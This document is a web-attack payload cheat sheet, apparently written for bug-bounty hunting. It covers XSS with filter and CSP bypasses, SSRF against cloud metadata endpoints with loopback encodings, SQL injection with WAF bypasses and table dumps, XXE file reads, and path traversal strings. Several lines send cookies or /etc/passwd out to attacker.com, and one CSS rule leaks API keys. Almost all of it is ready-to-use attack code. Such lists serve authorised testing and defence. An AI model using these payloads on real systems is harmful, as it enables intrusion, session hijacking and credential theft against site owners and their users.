## XSS PAYLOADS

### Basic Probes
```javascript
<script>alert(document.domain)</script>
<img src=x onerror=alert(document.domain)>
<svg onload=alert(document.domain)>
"><script>alert(1)</script>
'><img src=x onerror=alert(1)>
javascript:alert(document.domain)
```

### Payload Splitting & URL Parser Quirk

```javascript
// Nested script — filter strips <script> once, parser reassembles
<scr<script>ipt>alert(1)</script>

// Event attribute concat — filter looks for "javascript:" whole
<svg onload='jav'+'ascript:alert(1)'></svg>

// Entity encoding — filter matches raw, browser decodes
<svg/onload=&#106;&#97;&#118;&#97;&#115;&#99;&#114;&#105;&#112;&#116;:alert(1)>

// HTML comment interleave
<script>/*<script>*/alert(1)//</script>

// Dynamic DOM sink
<input id=x value="alert(1)"><script>eval(document.getElementById('x').value)</script>

// Non-special scheme → sanitizer .pathname strips one scheme, reveals next
?next=lol:javascript:alert(1)
?next=lol:data:text/html,<script>alert(1)</script>

// WAF tokens blocked: split data: and hex-escape <
a='\x3c'; b='dat';
a+'script src='+b+'a:text/javascript;base64,<B64>'+a+'/script\x3e'
```

- `new URL("lol:javascript:alert(1)", base).pathname` → `javascript:alert(1)`.
- Carrier `window.name` untuk parameter yang hanya boleh `lol:javascript:name`.
- Detail: `hunt-dom` Phase 7, `hunt-parser-bypass` §3b.

### Cookie Theft (proof of impact)
```javascript
<script>document.location='https://attacker.com/c?c='+document.cookie</script>
<img src=x onerror="fetch('https://attacker.com?c='+document.cookie)">
<script>fetch('https://attacker.com?c='+btoa(document.cookie))</script>
```

### CSP Bypass Techniques
```javascript
// If unsafe-inline blocked — use fetch/XHR
<img src=x onerror="fetch('https://attacker.com?d='+btoa(document.cookie))">

// If script-src nonce present — find nonce reflection
<script nonce="NONCE_FROM_PAGE">alert(1)</script>

// Angular template injection (bypasses many CSPs)
{{constructor.constructor('alert(1)')()}}

// Allowlisted CDN gadgets (read live CSP first; detail: hunt-dom Phase 9)
// cdn.jsdelivr.net → any public GitHub repo / npm package you own
<script src="https://cdn.jsdelivr.net/gh/<you>/poc-<handle>-<ts>@main/x.js"></script>
// cdnjs.cloudflare.com (+ 'unsafe-eval') → AlpineJS executes attributes
<script src="https://cdnjs.cloudflare.com/ajax/libs/alpinejs/3.10.5/cdn.min.js" defer></script>
<div x-data x-init="alert(document.domain)"></div>

// CSS-only injection (no script) → attribute exfil, breakout from a property value
',arial;} div[data-api-key^="sk_a"]{background:url(https://OOB/l?c=a)} /*

// React dangerouslySetInnerHTML reflection
// Vue v-html binding

// mXSS (mutation-based XSS)
<noscript><p title="</noscript><img src=x onerror=alert(1)>">

// Polyglot (works in HTML/JS/CSS context)
'">><marquee><img src=x onerror=confirm(1)></marquee>"></plaintext\></|\><plaintext/onmouseover=prompt(1)><script>prompt(1)</script>@gmail.com<isindex formaction=javascript:alert(/XSS/) type=submit>'-->"></script><script>alert(1)</script>
```

### DOM XSS Sources and Sinks
```javascript
// Sources (user-controlled input)
location.hash
location.search
location.href
document.referrer
window.name
document.URL

// Sinks (dangerous)
innerHTML = SOURCE
outerHTML = SOURCE
document.write(SOURCE)
eval(SOURCE)
setTimeout(SOURCE, ...)   // string form
setInterval(SOURCE, ...)
new Function(SOURCE)
element.src = SOURCE      // javascript: URI
element.href = SOURCE
location.href = SOURCE
```

---

## SSRF PAYLOADS

### Cloud Metadata
```bash
# AWS
http://169.254.169.254/latest/meta-data/
http://169.254.169.254/latest/meta-data/iam/security-credentials/
http://169.254.169.254/latest/meta-data/iam/security-credentials/ROLE-NAME
http://169.254.169.254/latest/user-data/
http://169.254.169.254/latest/dynamic/instance-identity/document

# GCP
http://metadata.google.internal/computeMetadata/v1/instance/service-accounts/default/token
# Header: Metadata-Flavor: Google

# Azure IMDS
http://169.254.169.254/metadata/instance?api-version=2021-02-01
# Header: Metadata: true
```

### Internal Service Fingerprinting
```bash
http://localhost:6379      # Redis (unauthenticated, RESP protocol)
http://localhost:9200      # Elasticsearch (/_cat/indices)
http://localhost:27017     # MongoDB (binary — check for connection refused vs timeout)
http://localhost:8080      # Admin panel
http://localhost:2375      # Docker API — GET /containers/json
http://localhost:10.96.0.1:443  # Kubernetes API server
```

### SSRF IP Bypass Payloads
```bash
# All of these map to 127.0.0.1:
http://2130706433          # decimal
http://0177.0.0.1          # dotted octal
http://017700000001        # packed octal (single integer)
http://0x7f.0x0.0x0.0x1   # dotted hex
http://0x7f000001          # packed hex (single integer)
http://127.1               # short form
http://127.0.0.0           # subnet/shorthand tricks
http://[::1]               # IPv6 loopback
http://[::ffff:127.0.0.1]  # IPv4-mapped IPv6
http://[::ffff:0x7f000001] # mixed hex IPv6

# Wildcard DNS — hostname allowlist vs IP blocklist (nip.io / sslip.io / xip.io)
http://127.0.0.1.nip.io/
http://2130706433.nip.io/
http://169.254.169.254.nip.io/latest/meta-data/
http://foo.10.0.0.5.nip.io/

# DNS rebinding: A→external, then resolves to internal after allowlist check

# Redirect chain (Vercel pattern):
# If filter only checks initial URL but follows redirects:
http://allowed-domain.com/redirect?to=http://169.254.169.254/
```

---

## SQL INJECTION PAYLOADS

### Detection
```sql
'
''
`
')
'))
' OR '1'='1
' OR 1=1--
' OR 1=1#
' UNION SELECT NULL--
'; WAITFOR DELAY '0:0:5'--   -- MSSQL time-based
'; SELECT SLEEP(5)--          -- MySQL time-based
' OR SLEEP(5)--
```

### Union-Based (determine column count)
```sql
' UNION SELECT NULL--
' UNION SELECT NULL,NULL--
' UNION SELECT NULL,NULL,NULL--
' UNION SELECT 'a',NULL,NULL--
```

### Fingerprint + Prove Readable Data (read-only PoC)
```sql
-- pick DBMS by stack: .asp/IIS→MSSQL, .php→MySQL, Java/Python→PG/Oracle
-- column count first:  ' ORDER BY 1--  ↑ until error = N-1 cols
0' UNION SELECT NULL,'MARKER',NULL--               -- find a displayable column
-- fingerprint + identity (ONE readable value = valid finding):
0' UNION SELECT NULL,@@version,NULL--              -- MSSQL/MySQL
0' UNION SELECT NULL,version(),NULL--              -- PostgreSQL
0' UNION SELECT NULL,SYSTEM_USER,NULL--            -- MSSQL (current_user / USER() elsewhere)
-- schema walk + one-request dump of a sensitive table:
0' UNION SELECT NULL,TABLE_NAME,NULL FROM INFORMATION_SCHEMA.TABLES--   -- MySQL/MSSQL/PG (Oracle: ALL_TABLES)
-- MySQL GROUP_CONCAT() · MSSQL/PG STRING_AGG() · Oracle LISTAGG()  → dump in one request
```
Reading a credentials/config table is a valid standalone finding — submit on data, not a 500. (DB→OS escalation only if the DB user is sysadmin/superuser AND host exec is in scope.)

### Blind SQLi (time-based confirmation)
```sql
# MySQL
' AND SLEEP(5)--
# PostgreSQL
' AND pg_sleep(5)--
# MSSQL
'; WAITFOR DELAY '0:0:5'--
# Oracle
' AND 1=dbms_pipe.receive_message('a',5)--
```

### WAF Bypass
```sql
/*!50000 SELECT*/ * FROM users     -- MySQL inline comment
SE/**/LECT * FROM users             -- comment injection
SeLeCt * FrOm uSeRs                -- case variation
%27 OR %271%27=%271                 -- URL encoding
ʼ OR ʼ1ʼ=ʼ1                       -- Unicode apostrophe
```

---

## XXE PAYLOADS

### Classic File Read
```xml
<?xml version="1.0"?>
<!DOCTYPE foo [<!ENTITY xxe SYSTEM "file:///etc/passwd">]>
<foo>&xxe;</foo>
```

### Blind OOB via HTTP (DNS confirmation)
```xml
<?xml version="1.0"?>
<!DOCTYPE foo [<!ENTITY xxe SYSTEM "http://attacker.burpcollaborator.net/xxe">]>
<foo>&xxe;</foo>
```

### Blind OOB via DNS + Data Exfil
```xml
<?xml version="1.0"?>
<!DOCTYPE foo [
  <!ENTITY % data SYSTEM "file:///etc/passwd">
  <!ENTITY % param1 "<!ENTITY exfil SYSTEM 'http://attacker.com/?%data;'>">
  %param1;
]>
<foo>&exfil;</foo>
```

### XXE via DOCX/SVG/PDF Upload
- SVG: `<image href="file:///etc/passwd" />`
- DOCX: malicious XML in `word/document.xml` with external entity

### XXE via XML Importer (translation/config/Office)

```xml
<?xml version="1.0" encoding="UTF-8"?>
<!DOCTYPE resources [
  <!ENTITY xxe SYSTEM "file:///etc/passwd">
]>
<resources><string name="test_key">&xxe;</string></resources>
```

- Importer: Android XML, XLIFF, `.resx`, stringsdict, DOCX.
- `http://169.254.169.254/latest/meta-data/` untuk SSRF.
- Blind: entity ke collaborator; error-based jika output tidak terlihat.
- Pola nyata: Tolgee CVE-2026-32251 (6 parser tanpa hardening).

---

## PATH TRAVERSAL PAYLOADS

```bash
../../../etc/passwd
....//....//....//etc/passwd
..%2F..%2F..%2Fetc%2Fpasswd
%2e%2e%2f%2e%2e%2f%2e%2e%2fetc%2fpasswd
..%252f..%252f..%252fetc%252fpasswd   # double URL encoding
/etc/passwd%00.jpg                     # null byte truncation
....\/....\/etc/passwd                 # mix of separators
/.&./.&./.&./.&./.&./etc/passwd        # dot-ampersand normalization (2026)
....//....//....//etc/passwd           # double-dot slash collapse
..;/..;/..;/etc/passwd                 # semicolon matrix
```

---
